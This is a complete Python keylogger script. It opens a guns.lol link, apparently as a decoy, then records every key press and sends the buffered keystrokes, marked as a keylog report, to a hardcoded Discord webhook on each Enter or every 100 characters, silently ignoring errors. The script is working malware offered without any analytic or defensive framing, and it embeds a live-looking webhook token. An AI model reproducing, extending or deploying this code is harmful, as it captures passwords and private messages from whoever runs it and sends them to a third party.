import keyboard
import requests
import threading
import webbrowser

WEBHOOK_URL = "https://discord.com/api/webhooks/1526913118591127622/RBIN3jKr3FxapvxbQnkFMmVnfkg524cMmHDJve_4ip8iDnM-fRqJFXmV8LtX_HGiCmku"

GUNS_LINK = "https://guns.lol/hf6s"

webbrowser.open(GUNS_LINK)

log_buffer = ""

def send_to_discord():
    global log_buffer
    if log_buffer:
        data = {
            "content": f"**[Keylog Report]**\n```{log_buffer}```"
        }
        try:
            requests.post(WEBHOOK_URL, json=data)
            log_buffer = "" 
        except Exception as e:
            pass

def on_key_press(event):
    global log_buffer
    
    
    if event.name == "space":
        log_buffer += " "
    elif event.name == "enter":
        log_buffer += " [ENTER]\n"
        send_to_discord() 
    elif event.name == "backspace":
        log_buffer = log_buffer[:-1]
    elif len(event.name) == 1: 
        log_buffer += event.name

    
    if len(log_buffer) >= 100:
        send_to_discord()


print("[*] Keylogger is running...")
keyboard.on_press(on_key_press)


keyboard.wait()
